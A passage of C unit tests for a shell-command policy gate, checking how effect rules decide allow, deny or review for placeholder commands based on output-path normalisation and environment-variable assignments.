        "{ replace_artifact other; submit alpha; submit beta; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.path = "/project/alpha";
  rule.first.path_length = sizeof("/project/alpha") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.second.path = rule.first.path;
  rule.second.path_length = rule.first.path_length;
  batch[0] = rule;
  batch[0].id = 826;
  batch[1].id = 827;
  batch[1].invalidating_write = &clobber;
  CHECK(sg_gate_set_effect_rules(gate, batch, 2) == SG_OK);
  check(gate, "assemble alpha && { replace_artifact elsewhere; submit alpha; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "assemble alpha && { replace_artifact alpha; submit alpha; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 826);
  rule.first.path = rule.second.path = NULL;
  rule.first.path_length = rule.second.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ probe >\"$destination\"; assemble alpha && submit beta; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  /* The dynamic redirect is not admitted by this CFG slice. Even with
   * a later build, a retained-only projection cannot prove freshness. */
  check(gate,
        "assemble alpha && assemble beta && "
        "{ probe >\"$destination\"; assemble alpha && submit alpha; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 822);
  check(gate,
        "assemble alpha && assemble beta && "
        "{ probe >alpha; assemble alpha && submit alpha; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(replace);
  st_policy_free(send);
  st_policy_free(build);
  st_policy_free(commands);
}

static void test_requested_staging_path(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("archive_tool unpack *");
  add_command_pattern(commands, "archive_tool unpack");
  add_command_pattern(commands, "archive_tool list *");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *scope = command_policy("archive_tool unpack *");
  add_command_pattern(scope, "archive_tool unpack");
  st_policy_t *shape = command_policy("archive_tool unpack *");
  const sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("archive_tool"),
      .operand_prefix = OPERAND_TEXT("--output="),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 151,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_IS,
                .path = "/project/stage",
                .path_length = sizeof("/project/stage") - 1,
                .owner_policy = scope,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "archive_tool unpack --output=./stage", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_tool unpack --output=/project/stage", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "archive_tool list --output=elsewhere", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exit 0; archive_tool unpack --output=elsewhere",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_tool unpack --output=elsewhere", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 151);
  check(gate, "archive_tool unpack", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 151);
  check(gate, "archive_tool unpack --output=\"$out\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 151);
  check(gate, "archive_tool unpack positional", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 151);

  rule.first.path = NULL;
  rule.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(scope);
  st_policy_free(commands);
}

static void test_requested_file_tree(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("archive_tool unpack *");
  add_command_pattern(commands, "archive_tool unpack * *");
  add_command_pattern(commands, "archive_tool unpack");
  add_command_pattern(commands, "archive_tool list *");
  add_command_pattern(commands, "cd *");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *scope = command_policy("archive_tool unpack *");
  add_command_pattern(scope, "archive_tool unpack * *");
  add_command_pattern(scope, "archive_tool unpack");
  st_policy_t *shape = command_policy("archive_tool unpack *");
  add_command_pattern(shape, "archive_tool unpack * *");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("archive_tool"),
      .operand_prefix = OPERAND_TEXT("--output="),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 161,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_IN_TREE,
                .path = "/project/stage",
                .path_length = sizeof("/project/stage") - 1u,
                .owner_policy = scope,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "archive_tool unpack --output=./stage", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_tool unpack --output=/project/stage/a/b",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_tool unpack --output=stage//./a/.", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "archive_tool unpack --output=stage-other", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 161);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 161);

  check(gate, "archive_tool unpack --output=stage/a/../b", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 161);
  check(gate, "archive_tool unpack --output=elsewhere/../stage",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 161);
  check(gate, "archive_tool unpack --output=stage/.../b", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "archive_tool unpack --output=stage/a..", SG_EFFECT_NO_MATCH, 0,
        0);
  sg_effect_rule_t legacy = rule;
  legacy.first.kind = SG_EFFECT_COMMAND_FILE_IS;
  legacy.first.path = "/project/stage/a/../b";
  legacy.first.path_length = sizeof("/project/stage/a/../b") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &legacy, 1) == SG_OK);
  check(gate, "archive_tool unpack --output=stage/a/../b", SG_EFFECT_NO_MATCH,
        0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  check(gate, "cd /project/stage && archive_tool unpack --output=folder",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd /elsewhere && archive_tool unpack --output=folder",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 161);
  check(gate, "cd /project/stage; archive_tool unpack --output=folder",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 161);
  check(gate,
        "cd /elsewhere; archive_tool unpack --output=/project/stage/folder",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then cd /project/stage; else cd /elsewhere; "
        "fi && archive_tool unpack --output=folder",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 161);
  check(gate,
        "if probe; then cd /project/stage && archive_tool unpack "
        "--output=folder; else cd /elsewhere && archive_tool unpack "
        "--output=folder; fi",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 161);

  sg_effect_rule_t filesystem_root = rule;
  filesystem_root.first.path = "/";
  filesystem_root.first.path_length = 1;
  CHECK(sg_gate_set_effect_rules(gate, &filesystem_root, 1) == SG_OK);
  check(gate, "archive_tool unpack --output=/", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_tool unpack --output=/elsewhere", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "archive_tool unpack --output=relative", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "archive_tool unpack --output=/../elsewhere", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 161);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t proof = rule;
  proof.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &proof, 1) == SG_OK);
  check(gate, "archive_tool unpack --output=stage/a", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_tool unpack --output=stages/a", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 161);
  check(gate, "archive_tool unpack --output=\"$destination\"",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_tool unpack --output=stage/x/../y", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "archive_tool unpack", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  check(gate, "archive_tool list --output=elsewhere", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "archive_tool unpack positional", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 161);
  check(gate, "archive_tool unpack --output=", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 161);
  check(gate, "archive_tool unpack --output=\"$destination\"",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 161);
  check(gate, "archive_tool unpack --output=stage/file >elsewhere",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exit 0; archive_tool unpack --output=elsewhere",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false && archive_tool unpack --output=elsewhere",
        SG_EFFECT_NO_MATCH, 0, 0);

  char mutable_root[] = "/project/stage";
  sg_effect_rule_t copied = rule;
  copied.first.path = mutable_root;
  CHECK(sg_gate_set_effect_rules(gate, &copied, 1) == SG_OK);
  mutable_root[9] = 'X';
  check(gate, "archive_tool unpack --output=stage/x", SG_EFFECT_NO_MATCH, 0, 0);
  const char *invalid[] = {"stage",           "/project/./stage",
                           "/project/stage/", "/project/../stage",
                           "/project//stage", ""};
  for (size_t j = 0; j < sizeof invalid / sizeof *invalid; ++j) {
    sg_effect_rule_t malformed = rule;
    malformed.first.path = invalid[j];
    malformed.first.path_length = strlen(invalid[j]);
    CHECK(sg_gate_set_effect_rules(gate, &malformed, 1) == SG_ERR_INVALID);
  }
  sg_effect_rule_t malformed = rule;
  malformed.second = malformed.first;
  malformed.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &malformed, 1) == SG_ERR_INVALID);
  check(gate, "archive_tool unpack --output=stage/x", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_rule_t exact = rule;
  exact.id = 160;
  exact.first.kind = SG_EFFECT_COMMAND_FILE_IS;
  exact.first.path = "/project/stage/item";
  exact.first.path_length = sizeof("/project/stage/item") - 1u;
  sg_effect_rule_t tree = rule;
  tree.first.path = "/project/stage/another";
  tree.first.path_length = sizeof("/project/stage/another") - 1u;
  sg_effect_rule_t both[] = {exact, tree};
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  check(gate, "archive_tool unpack --output=stage/item", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 161);
  both[1] = rule;
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  check(gate, "archive_tool unpack --output=stage/item", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "archive_tool unpack --output=stage/different", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 160);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_effect_operand_model_t last = model;
  last.argument = 0;
  last.from_end = true;
  sg_effect_rule_t shifted[] = {rule, rule};
  shifted[0].id = 160;
  shifted[1].first.operand_model = &last;
  CHECK(sg_gate_set_effect_rules(gate, shifted, 2) == SG_OK);
  check(gate, "archive_tool unpack --output=stage/one --output=outside",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 161);
  check(gate, "archive_tool unpack --output=outside --output=stage/two",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 160);
  check(gate, "archive_tool unpack --output=stage/one --output=stage/two",
        SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *other = command_policy("archive_tool unpack unrelated");
  sg_effect_rule_t scoped[] = {rule, rule, rule};
  scoped[0].id = 160;
  scoped[0].first.owner_policy = other;
  scoped[0].action = SG_EFFECT_DENY_IF;
  scoped[1].outcome = SG_VERDICT_REVIEW;
  scoped[2].id = 162;
  scoped[2].first.path = "/project/alternate";
  scoped[2].first.path_length = sizeof("/project/alternate") - 1u;
  scoped[2].action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, scoped, 3) == SG_OK);
  check(gate, "archive_tool unpack --output=elsewhere", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 162);
  check(gate, "archive_tool unpack --output=alternate", SG_EFFECT_MATCH,
        SG_VERDICT_REVIEW, 161);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(other);

  const char *root[] = {"/", "/project", "/project/stage", "/project/stage/a",
                        "/project/stages"};
  const char *spelling[] = {"stage",    "stage/a",    "stages",
                            "stage//a", "/elsewhere", "stage/a/.."};
  static const unsigned expected[] = {0x1f, 0x0f, 0x0b, 0x0a, 0x04};
  for (size_t j = 0; j < sizeof root / sizeof *root; ++j) {
    sg_effect_rule_t tested = rule;
    tested.first.path = root[j];
    tested.first.path_length = strlen(root[j]);
    CHECK(sg_gate_set_effect_rules(gate, &tested, 1) == SG_OK);
    for (size_t i = 0; i < sizeof spelling / sizeof *spelling; ++i) {
      char source[80];
      int len = snprintf(source, sizeof source,
                         "archive_tool unpack --output=%s", spelling[i]);
      CHECK(len > 0 && (size_t)len < sizeof source);
      sg_effect_status_t status = expected[j] & (1u << i) ? SG_EFFECT_NO_MATCH
                                  : i == 5                ? SG_EFFECT_UNKNOWN
                                                          : SG_EFFECT_MATCH;
      check(gate, source, status, status ? SG_VERDICT_DENY : 0,
            status ? 161 : 0);
    }
  }
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  char source[12000] = "";
  size_t used = 0;
  for (unsigned j = 0; j < 5; ++j) {
    const char *dir = j == 4 ? "outside" : "stage";
    int n = snprintf(source + used, sizeof source - used,
                     "archive_tool unpack --output=%s/", dir);
    CHECK(n > 0 && (size_t)n < sizeof source - used);
    used += (size_t)n;
    memset(source + used, (int)('a' + j), 1800);
    used += 1800;
    source[used++] = ';';
    source[used] = '\0';
  }
  sg_effect_rule_t overflow[] = {rule, rule};
  overflow[0].id = 160;
  overflow[0].first.path = "/";
  overflow[0].first.path_length = 1;
  CHECK(sg_gate_set_effect_rules(gate, overflow, 2) == SG_OK);
  check(gate, source, SG_EFFECT_MATCH, SG_VERDICT_DENY, 161);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].first.path = j % 2 ? "/project/stage" : "/project";
    large[j].first.path_length = strlen(large[j].first.path);
  }
  large[RULES - 1u].first.path = "/project/stage-other";
  large[RULES - 1u].first.path_length = sizeof("/project/stage-other") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check(gate, "archive_tool unpack --output=stage/item", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 14999);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  check(gate, "archive_tool unpack '--output=stage/a b'", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "archive_tool unpack --output=stage/a\\ b", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "archive_tool unpack '--output=stage/a b/../c'",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 161);
  check(gate, "archive_tool unpack '--output=stage a/b'", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 161);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(scope);
  st_policy_free(commands);
}

static void test_required_explicit_environment(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("sort_rows");
  add_command_pattern(commands, "inspect");
  add_command_pattern(commands, "exit 0");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *sort = command_policy("sort_rows");
  char assignment[] = "SORT_LOCALE=C";
  sg_effect_rule_t rule = {
      .id = 152,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_LITERAL,
                .environment_assignment = assignment,
                .environment_assignment_length = sizeof(assignment) - 1,
                .owner_policy = sort},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  assignment[sizeof(assignment) - 2] =
      'X'; /* Installed bytes are owned by the gate. */
  check(gate, "SORT_LOCALE='C' sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "SORT_LOCALE=POSIX SORT_LOCALE=C sort_rows", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "SORT_LOCALE=C SORT_LOCALE=POSIX sort_rows", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 152);
  check(gate, "SORT_LOCALE=C SORT_LOCALE+=other sort_rows", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 152);
  check(gate, "SORT_LOCALE=C SORT_LOCALE=$locale sort_rows", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 152);
  check(gate, "SORT_LOCALE=C inspect; sort_rows", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 152);
  check(gate, "inspect", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exit 0; sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "inspect && sort_rows", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 152);
  check(gate, "sort_rows | inspect", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 152);
  rule.first.environment_assignment = "SORT_LOCALE";
  rule.first.environment_assignment_length = sizeof("SORT_LOCALE") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(sort);
  st_policy_free(commands);
}

static void test_proved_environment_literal_mismatch(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("sort_rows");
  add_command_pattern(commands, "sort_rows *");
  add_command_pattern(commands, "export *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "false");
  st_policy_t *worker = command_policy("sort_rows");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 614,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_LITERAL,
                .environment_assignment = "FORMAT=A",
                .environment_assignment_length = sizeof("FORMAT=A") - 1u,
                .owner_policy = worker},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "FORMAT=A sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "FORMAT=other sort_rows", SG_EFFECT_MATCH, SG_VERDICT_DENY, 614);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 614);
  check(gate, "FORMAT= sort_rows", SG_EFFECT_MATCH, SG_VERDICT_DENY, 614);
  check(gate, "sort_rows", SG_EFFECT_NO_MATCH, 0, 0);

  check(gate, "FORMAT=other FORMAT=A sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "FORMAT=A FORMAT=other sort_rows", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 614);
  check(gate, "FORMAT='A' sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "FORMAT=A FORMAT=\"$mode\" sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "FORMAT=A FORMAT+=X sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "export FORMAT=other && sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false && FORMAT=other sort_rows", SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t strict = rule;
  strict.id = 615;
  strict.action = SG_EFFECT_REQUIRE;
  strict.outcome = SG_VERDICT_REVIEW;
  sg_effect_rule_t rules[] = {rule, strict};
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "sort_rows", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW, 615);
  check(gate, "FORMAT=other sort_rows", SG_EFFECT_MATCH, SG_VERDICT_DENY, 614);
  check(gate, "FORMAT=A sort_rows", SG_EFFECT_NO_MATCH, 0, 0);
  rules[0].id = 616;
  rules[1].outcome = SG_VERDICT_DENY;
  rules[1].first.environment_assignment = "MODE=A";
  rules[1].first.environment_assignment_length = sizeof("MODE=A") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "FORMAT=other sort_rows", SG_EFFECT_MATCH, SG_VERDICT_DENY, 616);
  check(gate, "FORMAT=A sort_rows", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 615);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_proved_launch_environment_presence(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  st_policy_t *commands = command_policy("build");
  add_command_pattern(commands, "build *");
  add_command_pattern(commands, "command -- build");
  add_command_pattern(commands, "export *");
  add_command_pattern(commands, "export -n *");
  add_command_pattern(commands, "unset -v *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "inspect");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "exit 0");
  st_policy_t *worker = command_policy("build");
  add_command_pattern(worker, "command -- build");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 613,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_DENY_IF,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_ABSENT,
                .environment_name = "TRACK",
                .environment_name_length = 5,
                .owner_policy = worker},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "build", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t hit =
      check_with_limits(gate, "export TRACK=demo && build", &limits,
                        SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  CHECK(hit.first_edge == UINT32_MAX);
  CHECK(graph.nodes[hit.first_owner].cmd.token_lens[0] == 5);
  CHECK(!memcmp(graph.nodes[hit.first_owner].cmd.tokens[0], "build", 5));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 613);
  check_with_limits(gate, "unset -v TRACK && build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=demo; build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  check_with_limits(gate, "TRACK= build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 613);
  check_with_limits(gate, "TRACK=\"$value\" build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 613);
  check_with_limits(gate, "unset -v TRACK && TRACK=local build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "unset -v TRACK && OTHER=local build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "TRACK=local build; build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 613);
  check_with_limits(gate, "export TRACK='' && build", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 613);

  check_with_limits(
      gate, "if probe; then export TRACK=a; else export TRACK=b; fi && build",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(
      gate, "if probe; then export TRACK=a; else unset -v TRACK; fi && build",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then export TRACK=a && build; else "
                    "unset -v TRACK && build; fi",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "export TRACK=a && { unset -v TRACK && build; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=a && { export -n TRACK && build; }",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);

  check_with_limits(gate, "export TRACK=demo && command -- build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "export TRACK=demo <config || build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=demo <config && build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "export TRACK=demo && ( command -- build )", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "export TRACK=demo && ( command -- exit 0 ) && build",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate,
                    "unset -v TRACK && ( builtin exit 0 <fixture ); build",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export TRACK=demo && ( umask 077; command -- build )",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(
      gate, "export TRACK=demo && ( ulimit -S -n 64 && command -- build )",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "export TRACK=demo && ( true ) && build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "unset -v TRACK && ( command -- build )", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "(export TRACK=demo); build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "false && TRACK=local build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exit 0; TRACK=local build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  const char inherited_source[] = "export TRACK=value && build";
  const char prefix_source[] = "TRACK=value build";
  sg_effect_result_t retained;
  CHECK(shell_dep_graph_parse(inherited_source, sizeof inherited_source - 1u,
                              "/project", NULL, &graph) == SHELL_DEP_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_NO_MATCH);
  CHECK(shell_dep_graph_parse(prefix_source, sizeof prefix_source - 1u,
                              "/project", NULL, &graph) == SHELL_DEP_OK);
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_MATCH && retained.rule_id == 613);

  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  check_with_limits(gate, "export TRACK=a && [[ a == a ]] | build", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "unset -v TRACK && [[ a == a ]] | build", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export TRACK=a && inspect | [[ a == a ]] && build",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 613);
  check_with_limits(gate, "export TRACK=a && inspect", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  static const char *arms[] = {"export TRACK=demo", "unset -v TRACK", "true"};
  for (unsigned left = 0; left < 3; ++left) {
    for (unsigned right = 0; right < 3; ++right) {
      char source[128];
      int len = snprintf(source, sizeof source,
                         "if probe; then %s; else %s; fi && build", arms[left],
                         arms[right]);
      CHECK(len > 0 && (size_t)len < sizeof source);
      bool expected = !left && !right;
      check_with_limits(gate, source, &limits,
                        expected ? SG_EFFECT_MATCH : SG_EFFECT_NO_MATCH,
                        expected ? SG_VERDICT_DENY : 0, expected ? 613 : 0);
    }
  }
  st_policy_t *private_worker = command_policy("build private");
  rule.first.owner_policy = private_worker;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "TRACK=local build private", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 613);
  check_with_limits(gate, "TRACK=local build public", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.owner_policy = worker;
